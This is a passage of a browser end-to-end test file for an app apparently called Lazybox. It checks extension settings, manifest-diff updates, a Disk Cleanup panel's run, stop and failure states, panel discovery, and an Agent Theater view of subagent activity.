    // ---- Settings → Extensions: the list, and turning one off.
    await page.keyboard.press('Meta+,');
    await page.getByRole('tab', { name: 'Extensions' }).click();
    const card = page.getByRole('listitem', { name: 'Mischief' });
    await expect(card).toContainText('On');
    await expect(page.getByRole('listitem', { name: 'Agent board' })).toContainText('Inspect task ownership');
    await checkCompoundLearningPage(page, f);
    // Know Me (the clone-me extension): installed and opened from the catalog; its page is test:know-me's.
    const knowMe = page.getByRole('list',{name:'Extension catalog'}).locator('li').filter({has:page.getByText('Know Me',{exact:true})});
    await knowMe.getByRole('button',{name:'Install',exact:true}).click();
    await page.getByRole('dialog',{name:'Allow Know Me?'}).getByRole('button',{name:'Allow and turn on'}).click();
    const knowMeDetails = page.getByRole('region', { name: 'Know Me details' });
    await expect(knowMeDetails.getByRole('switch', { name: 'Know Me on' })).toBeChecked();
    await page.getByRole('button', { name: 'Back to extensions' }).click();
    await knowMe.getByRole('button', { name: 'Open Know Me page', exact: true }).click();
    await expect(knowMeDetails.getByRole('list', { name: 'Remembered answers' })).toContainText('Naming convention?');
    await expect(knowMeDetails.getByRole('button', { name: /Teach Clone Me|Save preferences/ })).toHaveCount(0);

    // An edited copy of a bundled example: marked, compared, and replaced only when asked, the edit kept aside.
    const cloneManifest = await readFile(join(f.extensions.dir, 'clone-me', 'extension.yaml'), 'utf8');
    const editedManifest = cloneManifest.replace(/^description: .*$/m, 'description: My own wording.');
    await f.extensions.writeFile('clone-me', 'extension.yaml', editedManifest);
    f.extensions.shippedUpdates['clone-me'] = { name: 'Know Me', version: '2.0.0' };
    const updateNote = knowMeDetails.getByRole('note', { name: 'Update available' });
    await expect(updateNote).toContainText('Update available: you edited this extension. Lazybox ships Know Me version 2.0.0.');
    await updateNote.getByRole('button', { name: 'Show the difference' }).click();
    const compare = page.getByRole('dialog', { name: 'Difference from the shipped Know Me' });
    const changed = compare.getByRole('listitem', { name: 'extension.yaml' });
    await expect(changed).toContainText('- description: My own wording.');
    await expect(changed).toContainText('+ description: Tell your agents who you are and how you work');
    await shot('shipped-diff');
    await compare.getByRole('button', { name: 'Replace with the shipped version' }).click();
    await expect(compare).toHaveCount(0);
    await expect(updateNote).toHaveCount(0);
    assert.deepEqual(f.mutations.findLast(m => m.method === 'InstallExampleExtension').body, { example: 'clone-me', replaceEdited: true });
    assert.equal(await readFile(join(f.extensions.dir, '.retired', 'clone-me-2026-12-07', 'extension.yaml'), 'utf8'), editedManifest, 'the edited copy was not kept');
    assert.equal(await readFile(join(f.extensions.dir, 'clone-me', 'extension.yaml'), 'utf8'), cloneManifest);
    await expect(knowMeDetails.getByRole('switch', { name: 'Know Me on' })).toBeChecked();
    await page.getByRole('button', { name: 'Back to extensions' }).click();
    await shot('settings');
    await card.getByRole('button', { name: 'Details for Mischief' }).click();
    const enabled = page.getByRole('region', { name: 'Mischief details' }).getByRole('switch');
    await enabled.click();
    await expect(enabled).not.toBeChecked();
    await page.getByRole('button', { name: 'Back to extensions' }).click();
    await expect(card).toContainText('Off');
    assert.deepEqual(f.mutations.filter(m => m.method === 'SetExtensionEnabled').at(-1).body, { id: 'mischief' });
  }
  if (!full) {
    // What an approved extension may do, from its panel; then Settings.
    await page.getByRole('button', { name: 'What Agent board may do' }).click();
    const access = page.getByRole('dialog', { name: 'What Agent board may do' });
    await expect(access.getByRole('button', { name: 'Done' })).toBeFocused();
    await shot('access');
    await access.getByRole('button', { name: 'Done' }).click();
    const extensions = page.getByRole('navigation', { name: 'Pages' }).getByRole('button', { name: 'Extensions', exact: true });
    await extensions.click();
    await expect(extensions).toHaveAttribute('aria-current', 'page');
    await expect(page.getByRole('listitem', { name: 'Mischief' })).toContainText('Off');
    await expect(page.getByRole('listitem', { name: 'Mischief' }).getByRole('button', { name: 'Open Mischief', exact: true })).toHaveCount(0);
    await page.getByRole('button', { name: 'Open Mischief page', exact: true }).click();
    await expect(page.getByRole('region', { name: 'Mischief details' }).getByRole('switch')).not.toBeChecked();
    await page.reload();
    await expect(extensions).toHaveAttribute('aria-current', 'page');
    await expect(page.getByRole('region', { name: 'Mischief details' }).getByRole('switch')).not.toBeChecked();
    await page.getByRole('button', { name: 'Back to extensions' }).click();
    await page.getByRole('listitem', { name: 'Agent board' }).getByRole('button', { name: 'Open Agent board', exact: true }).click();
    await expect(page.frameLocator('iframe.extension-frame').frameLocator('iframe').getByRole('main', { name: 'Mission tasks' })).toBeVisible();
    await page.getByRole('button', { name: 'Manage Agent board' }).click();
    await expect(page.getByRole('region', { name: 'Agent board details' })).toBeVisible();
    await page.reload();
    await expect(page.getByRole('region', { name: 'Agent board details' })).toBeVisible();
    await page.getByRole('button', { name: 'Back to extensions' }).click();
    await expect(page.getByRole('list', { name: 'Extension catalog' })).toBeVisible();
    await page.keyboard.press('Meta+k');
    const palette = page.getByRole('dialog', { name: 'Command palette' });
    await palette.getByRole('combobox', { name: 'Search commands' }).fill('plugins');
    await palette.getByRole('option', { name: /Extensions settings/ }).click();
    await expect(extensions).toHaveAttribute('aria-current', 'page');
    await shot('settings');

  }
  // WebKit reports the malicious frame's refused top navigation on the page; nothing else may fail.
  await drainPageErrors(errors);
  assert.deepEqual(errors.filter(e => !/Unsafe JavaScript attempt to initiate navigation .* from frame with URL 'http:\/\/127\.0\.0\.1:\d+\/x\//.test(e)), []);
  await context.close();
}

async function diskCleanup(browser) {
  const page = await browser.newPage();
  const errors = [];
  await collectPageErrors(page, errors);
  await page.goto(url);
  await expect(page.getByRole('textbox', { name: 'Message', exact: true })).toBeEnabled();
  await f.extensions.installLegacy('disk-cleanup');
  await f.extensions.handle('ApproveExtension', { id: 'disk-cleanup', grants: ['scan:disk'] });
  // Another extension, without its grant, to switch to.
  await f.extensions.addFolder('bystander', {
    'extension.yaml': 'lazybox: 1\nname: Bystander\nversion: 0.0.1\ndescription: Another extension.\npanels:\n  - id: main\n    title: Bystander\n    entry: index.html\ngrants: []\n',
    'index.html': '<!doctype html><html><head><meta charset="utf-8"><title>Bystander</title><script src="_lazybox/lazybox.js"></script></head><body>Bystander</body></html>',
  });
  await f.extensions.handle('ApproveExtension', { id: 'bystander', grants: [] });
  f.runnerSettings.notices = ['disk-pressure-critical'];
  await page.evaluate(() => window.dispatchEvent(new Event('lazybox-settings-saved')));
  await page.getByRole('status', { name: 'Disk space is critically low on this Runner' }).getByRole('button', { name: 'Open Disk Cleanup' }).click();
  const cleanup = page.frameLocator('iframe.extension-frame').frameLocator('iframe');
  // The alert leaves once it has opened the panel, rather than cover it.
  await expect(page.getByRole('button', { name: 'Open Disk Cleanup' })).toHaveCount(0);
  // It opens beside the work: nothing is maximized, nothing is hidden.
  const workShown = async () => {
    await expect(page.getByRole('button', { name: 'Restore layout' })).toHaveCount(0);
    await expect(page.locator('.page-layout .panel-agents')).toBeVisible();
    await expect(page.locator('.page-layout .panel-chat')).toBeVisible();
    await expect(page.locator('iframe.extension-frame')).toBeVisible();
  };
  await workShown();
  await expect(cleanup.getByText('Waiting for the first scan.')).toBeVisible();
  await f.extensions.showSampleDiskReport();
  await page.getByRole('button', { name: 'Reload the extension' }).click();
  await expect(cleanup.getByText('28.0 GiB available now')).toBeVisible();
  const targets = cleanup.getByRole('listitem');
  await reviewShot(page, { path: '.cache/extensions-disk.png' });
  await cleanup.getByLabel('At least 1 GiB').check();
  await expect(targets).toHaveCount(1);
  await expect(targets.first()).toContainText('Unused container images');
  await cleanup.getByLabel('Find a cache or path').fill('caches/build');
  await expect(cleanup.getByText('0 of 3 targets shown')).toBeVisible();
  await cleanup.getByLabel('At least 1 GiB').uncheck();
  await expect(targets.first()).toContainText('Build cache');
  await expect(cleanup.getByText('620.0 MiB measured')).toBeVisible();
  await expect(targets.first()).toContainText('Packages recompile on the next build.');
  await cleanup.getByRole('button', { name: 'Clear filters' }).click();
  await expect(cleanup.getByText('10.6 GiB measured · 1 unknown')).toBeVisible();
  await cleanup.getByLabel('Unknown size').check();
  await expect(targets).toHaveCount(1);
  await expect(targets.first()).toContainText('Measurement timed out');
  await cleanup.getByText('Scan warnings · 1').click();
  await expect(cleanup.getByText('Temporary downloads could not be measured.')).toBeVisible();
  await cleanup.getByRole('button', { name: 'Clear filters' }).click();
  await expect(targets).toHaveCount(3);
  // Clean Go caches asks in a dialog that names what goes; cancelling starts nothing.
  const started = () => [...f.terminals.values()].filter(t => t.run).at(-1);
  const clean = page.getByRole('button', { name: 'Clean Go caches…' }), review = page.getByRole('button', { name: 'Review all targets…' });
  const dialog = page.getByRole('dialog', { name: 'Clean Go caches?' });
  const confirmClean = async () => { await clean.click(); await dialog.getByRole('button', { name: 'Clean Go caches', exact: true }).click(); };
  await clean.click();
  await expect(dialog).toContainText('can fail');
  for (const cache of ['Go build', 'golangci-lint', 'gopls', 'goimports', 'staticcheck']) await expect(dialog).toContainText(cache);
  await dialog.locator('footer').getByRole('button', { name: 'Cancel' }).click();
  await expect(dialog).toHaveCount(0);
  assert.equal(started(), undefined);
  // Confirmed, it runs in the panel: its state and time, no terminal, and the work stays on screen.
  await confirmClean();
  const run = page.getByRole('region', { name: 'Clean Go caches', exact: true });
  await expect(run.getByRole('status')).toHaveText('Running');
  assert.equal(started().run, 'disk-cleanup/go');
  assert.deepEqual(started().input, [], 'nothing is typed into it');
  await expect(clean).toBeDisabled(); await expect(review).toBeDisabled();
  await expect(page.locator('.panel-terminal')).toHaveCount(0);
  await expect(page.getByTestId('terminal')).toHaveCount(0);
  await workShown();
  await reviewShot(page, { path: '.cache/extensions-run.png' });
  await run.getByRole('button', { name: 'Show output' }).click();
  await expect(run.getByTestId('terminal')).toContainText('running disk-cleanup/go');
  await reviewShot(page, { path: '.cache/extensions-run-output.png' });
  await run.getByRole('button', { name: 'Hide output' }).click();
  // It shows in its own extension only.
  const picker = page.getByRole('combobox', { name: 'Extension panel' });
  await picker.selectOption('bystander/main');
  await expect(page.locator('iframe.extension-frame')).toBeVisible();
  await expect(run).toHaveCount(0);
  await picker.selectOption('disk-cleanup/main');
  await expect(run.getByRole('status')).toHaveText('Running');
  // One that does not stop is never called stopped.
  f.refuseStop = 'Clean Go caches has not stopped yet';
  await run.getByRole('button', { name: 'Stop' }).click();
  await expect(run.getByRole('alert')).toContainText('has not stopped yet');
  await expect(run.getByRole('status')).toHaveText('Running');
  f.refuseStop = '';
  // A reload finds it again: the Runner has it, not the page.
  await page.reload();
  await expect(run.getByRole('status')).toHaveText('Running');
  await workShown();
  await run.getByRole('button', { name: 'Stop' }).click();
  await expect(run.getByRole('status')).toHaveText('Stopped');
  await expect.poll(() => started()).toBe(undefined);
  // It goes on while its panel is closed, says when it ends, and is there again on return.
  await confirmClean();
  await expect(run.getByRole('status')).toHaveText('Running');
  await page.locator('.dv-tab').filter({ has: page.locator('[data-kind="extension"]') }).getByRole('button', { name: /^Close/ }).click();
  await expect(page.locator('iframe.extension-frame')).toHaveCount(0);
  started().finish(0);
  await expect(page.getByText('Clean Go caches: finished')).toBeVisible();
  // Another panel maximized gives way, so the work stays visible beside the extension.
  await page.locator('.dv-tab').filter({ has: page.locator('[data-kind="chat"]') }).first().dblclick();
  await expect(page.getByRole('button', { name: 'Restore layout' }).first()).toBeVisible();
  f.runnerSettings.notices = ['disk-pressure-tight'];
  await page.evaluate(() => window.dispatchEvent(new Event('lazybox-settings-saved')));
  await page.getByRole('button', { name: 'Open Disk Cleanup' }).click();
  await expect(run.getByRole('status')).toHaveText('Finished');
  await workShown();
  await run.getByRole('button', { name: 'Dismiss' }).click();
  await expect(run).toHaveCount(0);
  await expect.poll(() => started()).toBe(undefined);
  // A failure says so, with its output, and leaves the focus where the person types.
  await confirmClean();
  await expect(run.getByRole('status')).toHaveText('Running');
  const message = page.getByRole('textbox', { name: 'Message', exact: true });
  await message.click();
  started().finish(3);
  await expect(run.getByRole('status')).toHaveText('Failed: Exit code 3');
  await expect(run.getByTestId('terminal')).toContainText('finished with 3');
  await expect(message).toBeFocused();
  // A start the Runner refuses stays a failure: the run before it does not take its place.
  f.refuseRun = 'Legacy command unavailable';
  await confirmClean();
  await expect(run.getByRole('status')).toHaveText('Failed: Legacy command unavailable');
  await page.waitForTimeout(4500); // past the next look at the Runner's runs
  await expect(run.getByRole('status')).toHaveText('Failed: Legacy command unavailable');
  f.refuseRun = '';
  // Dismissing it also clears the run that ended before it.
  await run.getByRole('button', { name: 'Dismiss' }).click();
  await expect(run).toHaveCount(0);
  await expect.poll(() => started()).toBe(undefined);
  // A start whose answer was lost is found running, and its end is still announced here.
  f.loseRunReply = true;
  await confirmClean();
  await expect.poll(() => !!started()).toBe(true);
  f.loseRunReply = false;
  await expect(run.getByRole('status')).toHaveText('Running');
  started().finish(4);
  await expect(run.getByRole('status')).toHaveText('Failed: Exit code 4');
  await expect(page.getByText('Exit code 4', { exact: true })).toBeVisible();
  // Terminal panels already open, here and in another window, keep their own tab when the review starts.
  await page.setViewportSize({ width: 2000, height: 1000 }); // room for both side by side
  await page.getByRole('button', { name: 'Open terminal', exact: true }).click();
  const tabs = page.locator('.panel-terminal').getByRole('tab');
  await expect(tabs).toHaveCount(1);
  const mine = await tabs.first().textContent();
  const other = await (await browser.newContext({ viewport: { width: 1440, height: 900 } })).newPage();
  await collectPageErrors(other, errors);
  await other.goto(url);
  await other.getByRole('button', { name: 'Open terminal', exact: true }).click();
  const otherTabs = other.locator('.panel-terminal').getByRole('tab');
  await expect(otherTabs).toHaveCount(1);
  await review.click();
  const reviewing = page.getByRole('region', { name: 'Review cleanup targets' });
  await expect(reviewing.getByTestId('terminal')).toContainText('running disk-cleanup/all');
  await message.click();
  await page.waitForTimeout(2500); // past each Terminal panel's next look at the list
  await expect(message).toBeFocused();
  for (const shown of [tabs, otherTabs]) {
    await expect(shown).toHaveCount(1);
    assert.equal(await shown.first().textContent(), mine);
    await expect(shown.first()).toHaveAttribute('aria-selected', 'true');
  }
  await workShown();
  await reviewShot(page, { path: '.cache/extensions-run-review.png' });
  // Only when asked does it show there, and then in one place; a clean end there is a success.
  await reviewing.getByRole('button', { name: 'Open in Terminal' }).click();
  await expect(tabs).toHaveCount(2);
  await expect(page.locator('.panel-terminal').getByRole('tab', { name: 'Review cleanup targets' })).toHaveAttribute('aria-selected', 'true');
  await expect(reviewing.getByTestId('terminal')).toHaveCount(0);
  await expect(otherTabs).toHaveCount(1);
  // Closing that Terminal panel gives the review back to its own panel.
  await page.locator('.dv-tab').filter({ has: page.locator('[data-kind="terminal"]') }).getByRole('button', { name: /^Close/ }).click();
  await expect(reviewing.getByTestId('terminal')).toContainText('running disk-cleanup/all');
  await reviewing.getByRole('button', { name: 'Open in Terminal' }).click();
  await expect(reviewing.getByTestId('terminal')).toHaveCount(0);
  await expect(tabs).toHaveCount(2);
  started().finish(0);
  await expect(reviewing.getByRole('status')).toHaveText('Finished');
  await page.waitForTimeout(1500); // a shell's tab would have closed by now
  await expect(reviewing.getByRole('status')).toHaveText('Finished');
  await reviewing.getByRole('button', { name: 'Show here' }).click();
  await expect(reviewing.getByTestId('terminal')).toContainText('finished with 0');
  await expect(tabs).toHaveCount(1);
  await other.context().close();
  await checkDiskStorage(page);
  f.runnerSettings.notices = [];
  await drainPageErrors(errors);
  assert.deepEqual(errors, [], 'no page errors in Disk Cleanup');
  await page.close();
  await f.extensions.handle('RemoveExtension', { id: 'disk-cleanup' });
  await f.extensions.handle('RemoveExtension', { id: 'bystander' });
}

async function extensionPanelDiscovery(browser) {
  // Any installed extension, with multiple panels; no special case for a bundled ID.
  const manifest = `lazybox: 1\nname: Project Tools\nversion: 1.0.0\npanels:\n  - id: overview\n    title: Project Overview\n    entry: overview.html\n  - id: details\n    title: Build Details\n    entry: details.html\ngrants: []\nnetwork: []\n`;
  await f.extensions.addFolder('project-tools', {
    'extension.yaml': manifest,
    'overview.html': '<!doctype html><h1>Project overview content</h1>',
    'details.html': '<!doctype html><h1>Build details content</h1>',
  });
  await f.extensions.handle('ApproveExtension', { id: 'project-tools', grants: [] });
  const page = await browser.newPage();
  const errors = []; await collectPageErrors(page, errors);
  await page.goto(url);
  const openFromMenu = async name => {
    await page.locator('summary[aria-label="Panels"]').click();
    await page.locator('.panels-menu').getByRole('button', { name: `Open ${name}`, exact: true }).click();
  };
  await openFromMenu('Project Overview');
  await expect((await inner(page, 'overview.html')).getByRole('heading', { name: 'Project overview content' })).toBeVisible();
  await openFromMenu('Build Details');
  await expect((await inner(page, 'details.html')).getByRole('heading', { name: 'Build details content' })).toBeVisible();
  await expect(page.locator('iframe.extension-frame')).toHaveCount(2);
  // Search by extension name; each of its panels has a separate, named result.
  await page.keyboard.press('Meta+k');
  const palette = page.getByRole('dialog', { name: 'Command palette' });
  await palette.getByRole('combobox', { name: 'Search commands' }).fill('Project Tools');
  await expect(palette.getByRole('option', { name: /Open Build Details/ })).toBeVisible();
  await palette.getByRole('option', { name: /Open Project Overview/ }).click();
  await expect(page.locator('iframe.extension-frame')).toHaveCount(2);
  // Identity survives reload: reopening the first must not overwrite the second or add a duplicate.
  await page.reload();
  await expect(page.locator('iframe.extension-frame')).toHaveCount(2);
  await openFromMenu('Build Details');
  await expect(page.locator('iframe.extension-frame')).toHaveCount(2);
  await expect((await inner(page, 'overview.html')).getByRole('heading')).toHaveText('Project overview content');
  const addMenu = page.locator('.dock-add-menu').first();
  await addMenu.locator('summary').click();
  await addMenu.getByRole('button', { name: 'Open Build Details', exact: true }).click();
  await expect(page.locator('iframe.extension-frame')).toHaveCount(2);
  // Review state retains old approved access and remains directly launchable.
  await f.extensions.writeFile('project-tools', 'extension.yaml', manifest.replace('grants: []', 'grants: [read:sessions]'));
  await openFromMenu('Project Overview');
  await expect(page.locator('iframe.extension-frame')).toHaveCount(2);
  // Removing a named panel must not silently show another panel in its place.
  await f.extensions.writeFile('project-tools', 'extension.yaml', manifest.replace('  - id: details\n    title: Build Details\n    entry: details.html\n', ''));
  await expect(page.getByRole('status').filter({ hasText: 'The panel you opened is no longer available in Project Tools.' })).toBeVisible();
  await page.locator('summary[aria-label="Panels"]').click();
  await expect(page.locator('.panels-menu').getByRole('button', { name: 'Open Build Details', exact: true })).toHaveCount(0);
  await page.keyboard.press('Escape');
  await f.extensions.handle('RemoveExtension', { id: 'project-tools' });
  await page.locator('summary[aria-label="Panels"]').click();
  await expect(page.locator('.panels-menu').getByRole('button', { name: 'Open Project Overview', exact: true })).toHaveCount(0);
  await drainPageErrors(errors);
  assert.deepEqual(errors, [], 'no page errors while discovering and reopening installed extension panels');
  await page.close();
}

async function agentTheater(browser) {
  const chat = f.sessions.find(s => s.id === 'alpha-session');
  const journal = f.openEvents(chat.id);
  const reportAgent = (agentId, parentAgentId, name, prompt) => journal.push({
    type: 'agent_status', agentId, parentAgentId, name, agentKind: 'local_agent', status: 'running',
    providerDataJson: Buffer.from(JSON.stringify({ prompt })).toString('base64'),
  });
  reportAgent('child-review', 'root', 'Check the parser', 'Review the input format for compatibility.');
  chat.operations = theaterOperations('child-review');
  // A file touched before the panel opens: an ember on the map, never a replayed walk.
  chat.touches = [{ sequence: 1, path: 'api/owner.go', agentId: 'child-review', kind: 'read', atUnixMillis: Date.now() - 5000 }];
  const page = await browser.newPage();
  const errors = []; await collectPageErrors(page, errors);
  await page.goto(url);
  await f.power.waitForWindow();
  await page.locator('summary[aria-label="Panels"]').click();
  await page.getByRole('button', { name: 'New Extensions panel', exact: true }).click();
  const row = page.getByRole('listitem', { name: 'Agent Theater', exact: true });
  await row.getByRole('button', { name: 'Install' }).click();
  await page.getByRole('dialog', { name: 'Allow Agent Theater?' }).getByRole('button', { name: 'Allow and turn on' }).click();
  await page.getByRole('region', { name: 'Agent Theater details' }).getByRole('button', { name: 'Open Agent Theater', exact: true }).click();
  // Installed panels are everyday workspace tools: close it, then reopen without visiting management.
  await page.getByRole('button', { name: 'Close Agent Theater panel', exact: true }).click();
  await page.locator('summary[aria-label="Panels"]').click();
  await page.locator('.panels-menu').getByRole('button', { name: 'Open Agent Theater', exact: true }).click();
  await expect(page.locator('iframe.extension-frame')).toHaveCount(1);
  await page.keyboard.press('Meta+k');
  const palette = page.getByRole('dialog', { name: 'Command palette' });
  await palette.getByRole('combobox', { name: 'Search commands' }).fill('Agent Theater');
  await palette.getByRole('option', { name: /Open Agent Theater/ }).click();
  await expect(page.locator('iframe.extension-frame')).toHaveCount(1);
  const theater = page.frameLocator('iframe.extension-frame').frameLocator('iframe');
  await expect(theater.locator('#network-map .network-node[data-agent="child-review"]')).toBeVisible();
  await expect(theater.locator('.comet')).toHaveCount(0); // Opening a snapshot is not live traffic.
  const ops = theater.locator('#ops-list');
  const station = name => theater.locator('.ops-stations button').filter({ hasText: name });
  await expect(ops).toContainText('go test');
  await expect(ops).toContainText('Run tests · Command failed');
  const headline = theater.locator('#headline');
  await expect(headline).toContainText('Read …/owner.go');
  await expect(theater.locator('.flight')).toHaveCount(0);
  await expect(theater.locator('.ops-stations .arrival')).toHaveCount(0);
  await expect(station('Local')).toContainText('Setup approval');
  await expect(station('Devbox')).toContainText('2/3 ready');
  await station('Devbox').click();
  await expect(ops).toContainText('2 of 3 workloads ready');
  await expect(ops).not.toContainText('go test');
  await station('Git').click();
  await expect(ops).toContainText(/upstream|ahead/);
  await station('Local').click();
  await expect(ops).toContainText('storybook');
  await expect(ops).toContainText('Needs approval');
  await expect(station('Delivery')).toContainText('Check alerts');
  await expect(station('Git')).toContainText('Command finished');
  await station('Delivery').click();
  await expect(ops).toContainText('Production');
  await expect(station('Delivery')).toContainText('Deploy approval');
  await expect(theater.locator('.flight')).toHaveCount(0); // Workspace alerts have no agent.
  await station('Tests & runs').click();
  await expect(ops).toContainText('Managed runs');
  await expect(ops).toContainText('Agent requests');
  await expect(ops).toContainText(/No managed runs|Conversation|Workspace/);
  await theater.locator('#ops-all').click();
  const first = chat.agents.find(a => a.id === 'child-review');
  first.name = 'Check the parser';
  first.brief = 'Review the input format for compatibility.';
  first.agentType = 'Explore';
  first.phase = 'tool';
  first.tool = 'Bash';
  first.detail = 'Scanning tokenizer.go for grammar drift.';
  await theater.getByRole('button', { name: 'Check the parser — Working', exact: true }).click();
  await expect(theater.locator('#brief')).toContainText(first.brief);
  await expect(theater.locator('#detail-type')).toHaveText('Explore');
  await expect(theater.locator('#detail-state')).toContainText('Working · Running Bash');
  const workingNode = theater.locator('.network-node[data-agent="child-review"]');
  await expect(workingNode.locator('..').locator('.node-activity')).toHaveText('Running Bash');
  assert.equal(await workingNode.locator('..').locator('.node-pulse').evaluate(node => getComputedStyle(node).animationName), 'work-pulse');
  first.phase = 'thinking';
  await expect(workingNode.locator('..').locator('.node-activity')).toHaveText('Thinking');
  await theater.getByRole('button', { name: 'Activity labels', exact: true }).click();
  await expect(workingNode.locator('..').locator('.node-caption')).toHaveAttribute('display', 'none');
  await theater.getByRole('button', { name: 'Activity labels', exact: true }).click();
  await expect(workingNode.locator('..').locator('.node-caption')).toHaveAttribute('display', 'inline');
  first.status = 'waiting_input';
  await expect(workingNode.locator('..').locator('.node-activity')).toHaveText('Needs input');
  assert.equal(await workingNode.locator('..').locator('.node-pulse').evaluate(node => getComputedStyle(node).animationName), 'none');
  first.status = 'running'; first.phase = 'tool';
  await expect(workingNode.locator('..').locator('.node-activity')).toHaveText('Running Bash');
  await expect(theater.locator('#progress')).toContainText('Scanning tokenizer.go');
  first.tokens = 1234; first.toolUses = 3;
  await expect(theater.getByRole('button', { name: 'Check the parser — Working', exact: true }).locator('.tokens')).toHaveText('1.2k');
  await expect(theater.locator('#detail-usage')).toHaveText('1.2k tokens · 3 tool calls');
  // A background command is not an agent: it is counted and said, never listed.
  chat.agents.push({ id: 'suite', parentId: 'root', name: 'Run the scoring suite', kind: 'local_bash', status: 'done' });
  await expect(theater.locator('#results')).toContainText('1 background command not shown');
  await expect(theater.getByRole('button', { name: /Run the scoring suite/ })).toHaveCount(0);
  chat.agents = chat.agents.filter(agent => agent.id !== 'suite');
  await expect(theater.locator('#results')).not.toContainText('background command');
  await expect(theater.locator('#spend')).toContainText('1.2k tokens across agents');
  // Footsteps: the opening snapshot lit one star without motion; a new touch
  // by the same agent is a live walk from its last file, named in words too.
  const flight = (id, station) => theater.locator(`.flight[data-agent="${id}"][data-station="${station}"]`);
  // An earlier call ends after a later request. Its sequence and request time stay put.
  chat.operations[1].state = 'failed';
  await expect(headline).toContainText('Check the parser · Start local development');
  await expect(headline).toContainText('Command failed');
  await expect(flight('child-review', 'local')).toHaveCount(1);
  await theater.locator('#show-files').click();
  await expect(theater.locator('.flight')).toHaveCount(0);
  const atlas = theater.locator('#atlas-map');
  await expect(atlas).toHaveAttribute('data-stars', '1');
  await expect(atlas).toHaveAttribute('data-walks', '0');
  await expect(theater.locator('#atlas-list .atlas-row')).toHaveCount(1);
  chat.touches.push({ sequence: 2, path: 'parser/tokenizer.go', agentId: 'child-review', kind: 'edit', atUnixMillis: Date.now() });
  await expect(atlas).toHaveAttribute('data-stars', '2');
  await expect(atlas).toHaveAttribute('data-walks', '1');
  await expect(theater.locator('#atlas-event')).toHaveText('Check the parser asked to edit parser/tokenizer.go');
  await expect(theater.locator('#atlas-list .atlas-row').first()).toHaveAttribute('data-kind', 'edit');
  await expect(theater.locator('#atlas-list .atlas-row').first()).toHaveAccessibleName(/^parser\/tokenizer\.go — Check the parser asked to edit it/);
  chat.operations.push({ sequence: 6, agentId: 'child-review', atUnixMillis: Date.now(), station: 'run', label: 'go test', state: 'failed' });
  await expect(headline).toContainText('Run tests');
  await expect(flight('child-review', 'run')).toHaveCount(1);
  await expect(station('Tests & runs')).toHaveAttribute('data-tone', 'bad');
  chat.touches.push({ sequence: 3, path: 'README.md', agentId: 'root', kind: 'read', atUnixMillis: Date.now() });
  await expect(theater.locator('#atlas-event')).toHaveText('Main agent asked to read README.md');
  await expect(atlas).toHaveAttribute('data-walks', '1'); // The main agent's first file starts no walk.
  await theater.locator('#atlas-list .atlas-row[data-agent="child-review"]').first().click();
  await expect(theater.locator('#detail-name')).toHaveText('Check the parser');
  await expect(theater.locator('#atlas-empty')).not.toBeVisible();
  await theater.getByRole('button', { name: 'Clear map', exact: true }).click();
  await expect(atlas).toHaveAttribute('data-stars', '0');
  await expect(theater.locator('#atlas-empty')).toBeVisible(); // An empty map says what will appear.
  // Real paths share a long prefix and run deep: every file under one member
  // repository, six folders down. They must still spread into a cluster per
  // folder across the map, never pile into one corner of it.
  const deep = ['services/billing/src/billing_service/invoice_worker.py', 'services/billing/src/billing_service/store.py', 'services/billing/tests/test_worker.py',
    'services/gateway/src/gateway_service/tools/session_tokens.py', 'services/gateway/tests/test_session_tokens.py',
    'clients/python/src/acme_sdk/client.py', 'clients/python/src/acme_sdk/cli/commands.py', 'clients/python/tests/test_cli_admin.py',
    'libraries/metrics/src/acme_metrics/measures.py', 'libraries/metrics/tests/test_measures.py', 'tools/bench/tests/test_runner.py'];
  chat.touches = deep.map((path, index) => ({ sequence: 10 + index, path: 'backend/' + path, agentId: index % 2 ? 'child-review' : 'root', kind: index % 3 ? 'edit' : 'read', atUnixMillis: Date.now() }));
  await expect(atlas).toHaveAttribute('data-stars', String(deep.length));
  // The canvas says in words what it shows (how the clusters are placed is
  // proved without a browser: scripts/theater-geometry.test.mjs).
  await expect(atlas).toHaveAccessibleName(/^11 files touched in 10 folders under backend\./);
  await expect(theater.locator('#atlas-empty')).not.toBeVisible();
  // Hovering a star names it under the map, and nothing below the map moves: the
  // section keeps one height, or the task list would jump under the pointer.
  const sectionHeight = () => theater.locator('#atlas').evaluate(node => node.getBoundingClientRect().height);
  const still = await sectionHeight();
  await expect(async () => {
    const { x, y } = await atlas.evaluate((canvas, paths) => {
      const box = canvas.getBoundingClientRect();
      return layoutFootsteps(paths, { w: box.width, h: box.height }).at.get(paths[0]);
    }, deep.map(path => 'backend/' + path));
    await atlas.hover({ position: { x, y } });
    await expect(theater.locator('#atlas-selection')).toContainText('billing_service/invoice_worker.py', { timeout: 500 });
  }).toPass();
  assert.equal(await sectionHeight(), still, 'hovering a star does not move what is under the map');
  await page.mouse.move(2, 2);
  chat.touches.push({ sequence: 40, path: 'backend/docs/a-new-folder/with/a/long/path/to/wrap/the/caption/notes.md', agentId: 'root', kind: 'read', atUnixMillis: Date.now() });
  await expect(theater.locator('#atlas-event')).toContainText('a-new-folder');
  assert.equal(await sectionHeight(), still, 'a new touch does not move what is under the map');
  // A late failure must keep its place in a burst, even when its
  // original request is older than all the new file activity.
  chat.operations.push({ sequence: 7, agentId: 'child-review', atUnixMillis: Date.now(), station: 'run', label: 'go test', state: 'requested' });
  await expect(headline).toContainText('Run tests');
  await expect(station('Tests & runs')).toContainText('Requested');
  await expect(station('Tests & runs')).toHaveClass(/arrival/);
  await expect(station('Tests & runs')).not.toHaveClass(/arrival/); // The request must finish animating before the failure.
  chat.operations.at(-1).state = 'failed';
  for (let i = 0; i < 6; i++) chat.touches.push({ sequence: 41 + i, path: 'src/' + i + '.go', agentId: 'root', kind: 'read', atUnixMillis: Date.now() });
  await expect(headline).toContainText('Command failed');
  await expect(station('Tests & runs')).toHaveClass(/arrival/);
  // A second visitor to the same file cannot refresh the first visitor's age.
  chat.touches.push({ sequence: 47, path: 'shared.go', agentId: 'child-review', kind: 'read', atUnixMillis: Date.now() - 200000 },
    { sequence: 48, path: 'shared.go', agentId: 'root', kind: 'read', atUnixMillis: Date.now() });
  await expect(theater.locator('#atlas-event')).toContainText('shared.go');
  await expect(atlas).toHaveAccessibleName(/Recent file requests by Main agent\.$/);
  await theater.locator('#show-agents').click();
  const child = { id: 'nested-review', parentId: first.id, name: 'Review regression coverage', kind: 'agent', status: 'running' };
  // Claude child-start snapshots may have no turn timestamp.
  chat.agents.push(child);
  const nestedPrompt = 'Check which regression cases are missing.';
  child.brief = nestedPrompt;
